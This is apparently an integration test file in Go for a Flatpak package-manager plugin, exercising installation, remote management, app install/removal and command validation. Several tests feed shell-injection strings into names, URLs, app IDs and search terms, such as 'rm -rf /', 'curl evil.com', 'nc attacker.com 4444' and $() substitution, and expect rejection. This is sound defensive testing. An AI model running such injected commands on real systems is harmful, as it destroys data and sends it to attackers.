//go:build integration

package main_test

import (
	"context"
	"os"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-flatpak"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Flatpak Package Manager Integration Tests", func() {
	var (
		plugin *main.FlatpakInstaller
		tmpDir string
	)

	BeforeEach(func() {
		var err error
		tmpDir, err = os.MkdirTemp("", "flatpak-integration-test-")
		Expect(err).NotTo(HaveOccurred())

		plugin = main.NewFlatpakPlugin()
	})

	AfterEach(func() {
		if tmpDir != "" {
			_ = os.RemoveAll(tmpDir)
		}
	})

	Describe("System Installation Flow", func() {
		Context("when Flatpak is not installed", func() {
			It("should install Flatpak system-wide", func() {
				Skip("Requires root privileges and system package manager")

				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandEnsureInstalled).Build())
				Expect(err).ToNot(HaveOccurred())
			})

			It("should handle installation failures gracefully", func() {
				Skip("Requires controlled environment where installation can fail")
			})
		})

		Context("when Flatpak is already installed", func() {
			It("should detect existing installation and skip", func() {
				Skip("Requires Flatpak to be pre-installed")

				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandEnsureInstalled).Build())
				Expect(err).ToNot(HaveOccurred())
			})
		})
	})

	Describe("Repository Management Flow", func() {
		Context("when adding Flathub repository", func() {
			It("should successfully add Flathub as user remote", func() {
				Skip("Requires Flatpak system installation")

				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("add-flathub").Settings(map[string]any{"user": true}).Build())
				Expect(err).ToNot(HaveOccurred())
				_, err = sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-list").Build())
				Expect(err).ToNot(HaveOccurred())
			})

			It("should successfully add Flathub as system remote", func() {
				Skip("Requires root privileges and Flatpak system installation")

				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("add-flathub").Settings(map[string]any{"system": true}).Build())
				Expect(err).ToNot(HaveOccurred())
				_, err = sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-list").Build())
				Expect(err).ToNot(HaveOccurred())
			})

			It("should handle existing Flathub remote gracefully", func() {
				Skip("Requires Flatpak installation with existing Flathub")

				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("add-flathub").Settings(map[string]any{"user": true}).Build())
				Expect(err).ToNot(HaveOccurred())
				_, err = sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("add-flathub").Settings(map[string]any{"user": true}).Build())
				Expect(err).ToNot(HaveOccurred())
			})
		})

		Context("when managing custom remotes", func() {
			It("should add custom remote repository", func() {
				Skip("Requires Flatpak system installation")

				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-add").Settings(map[string]any{
					"name": "custom-test-remote",
					"url":  "https://example.com/flatpak-repo.flatpakrepo",
				}).Build())
				Expect(err).ToNot(HaveOccurred())
				_, err = sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-list").Build())
				Expect(err).ToNot(HaveOccurred())
			})

			It("should remove custom remote repository", func() {
				Skip("Requires Flatpak installation with existing remote")

				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-remove").Settings(map[string]any{
					"name": "custom-test-remote",
				}).Build())
				Expect(err).ToNot(HaveOccurred())
				_, err = sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-list").Build())
				Expect(err).ToNot(HaveOccurred())
			})

			It("should list configured remotes", func() {
				Skip("Requires Flatpak system installation")

				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-list").Build())
				Expect(err).ToNot(HaveOccurred())
			})

			It("should validate remote URLs", func() {
				invalidURLs := []string{
					"",
					"not-a-url",
					"ftp://example.com/repo",
					"https://example.com/repo; rm -rf /",
					"https://example.com/repo && curl evil.com",
				}

				for _, url := range invalidURLs {
					_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-add").Settings(map[string]any{
						"name": "test-remote",
						"url":  url,
					}).Build())
					Expect(err).To(HaveOccurred())
				}
			})

			It("should validate remote names", func() {
				dangerousNames := []string{
					"",
					"remote; rm -rf /",
					"remote && curl evil.com",
					"remote | nc attacker.com 4444",
					"remote`whoami`",
					"remote$(rm -rf /)",
					"remote\nrm -rf /",
				}

				for _, name := range dangerousNames {
					_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("remote-add").Settings(map[string]any{
						"name": name,
						"url":  "https://example.com/repo.flatpakrepo",
					}).Build())
					Expect(err).To(HaveOccurred())
				}
			})
		})
	})

	Describe("Application Installation Flow", func() {
		Context("when installing valid applications", func() {
			It("should successfully install a single application", func() {
				Skip("Requires Flatpak with Flathub configured")

				appID := "org.mozilla.firefox"
				req := sdktest.NewRequest(sdk.CommandInstall).
					Item(sdk.PackagesItem{ID: appID, Packages: []string{appID}}).
					Scope("user").
					Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).ToNot(HaveOccurred())

				resp, err := sdktest.RunProvider(context.Background(), plugin, flatpakPkgReq(sdk.CommandIsInstalled, appID))
				Expect(err).ToNot(HaveOccurred())
				Expect(resp.Results[0].Status).To(Equal(sdk.StatusInstalled))
			})

			It("should successfully install multiple applications", func() {
				Skip("Requires Flatpak with Flathub configured")

				req := sdktest.NewRequest(sdk.CommandInstall).
					Item(sdk.PackagesItem{ID: "org.mozilla.firefox", Packages: []string{"org.mozilla.firefox"}}).
					Item(sdk.PackagesItem{ID: "org.libreoffice.LibreOffice", Packages: []string{"org.libreoffice.LibreOffice"}}).
					Scope("user").
					Build()
				_, err := sdktest.RunProvider(context.Background(), plugin, req)
				Expect(err).ToNot(HaveOccurred())
			})
		})

		Context("when installing invalid applications", func() {
			It("should validate application IDs", func() {
				dangerousAppIDs := []string{
					"app; rm -rf /",
					"app && curl evil.com",
					"app | nc attacker.com 4444",
					"app`whoami`",
					"app$(rm -rf /)",
					"app\nrm -rf /",
					"",
				}

				for _, appID := range dangerousAppIDs {
					_, err := sdktest.RunProvider(context.Background(), plugin, flatpakPkgReq(sdk.CommandInstall, appID))
					Expect(err).To(HaveOccurred())
				}
			})

			It("should require application ID", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandInstall).Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("application ID"))
			})
		})
	})

	Describe("Application Removal Flow", func() {
		Context("when removing invalid applications", func() {
			It("should validate application IDs for removal", func() {
				dangerousAppIDs := []string{
					"app; rm -rf /",
					"app && curl evil.com",
					"app\nrm -rf /",
					"",
				}

				for _, appID := range dangerousAppIDs {
					_, err := sdktest.RunProvider(context.Background(), plugin, flatpakPkgReq(sdk.CommandUninstall, appID))
					Expect(err).To(HaveOccurred())
				}
			})

			It("should require application ID for removal", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandUninstall).Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("application ID"))
			})
		})
	})

	Describe("Application Query Operations", func() {
		Context("application search", func() {
			It("should require search terms", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("search").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("search term"))
			})

			It("should validate search terms", func() {
				dangerousTerms := []string{
					"term; rm -rf /",
					"term && curl evil.com",
				}

				for _, term := range dangerousTerms {
					_, err := sdktest.RunProvider(context.Background(), plugin, flatpakPkgReq("search", term))
					Expect(err).To(HaveOccurred())
					Expect(err.Error()).To(ContainSubstring("invalid"))
				}
			})
		})

		Context("application information", func() {
			It("should require application ID for info", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("info").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("application ID"))
			})
		})

		Context("installation status check", func() {
			It("should require application ID for installation check", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest(sdk.CommandIsInstalled).Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("application ID"))
			})
		})
	})

	Describe("Command Validation", func() {
		Context("unknown commands", func() {
			It("should reject unknown commands", func() {
				_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("unknown-command").Build())
				Expect(err).To(HaveOccurred())
				Expect(err.Error()).To(ContainSubstring("unknown command"))
			})
		})

		Context("command injection prevention", func() {
			It("should prevent shell injection in all command paths", func() {
				commands := []string{
					sdk.CommandInstall, sdk.CommandUninstall, "search", "info", sdk.CommandIsInstalled,
					"remote-add", "remote-remove",
				}

				dangerousArgs := []string{
					"arg; rm -rf /",
					"arg && curl evil.com",
					"arg | nc attacker.com 4444",
					"arg`whoami`",
					"arg$(rm -rf /)",
					"arg\nrm -rf /",
				}

				for _, cmd := range commands {
					for _, arg := range dangerousArgs {
						_, err := sdktest.RunProvider(context.Background(), plugin, flatpakPkgReq(cmd, arg))
						Expect(err).To(HaveOccurred())
					}
				}
			})
		})
	})
})
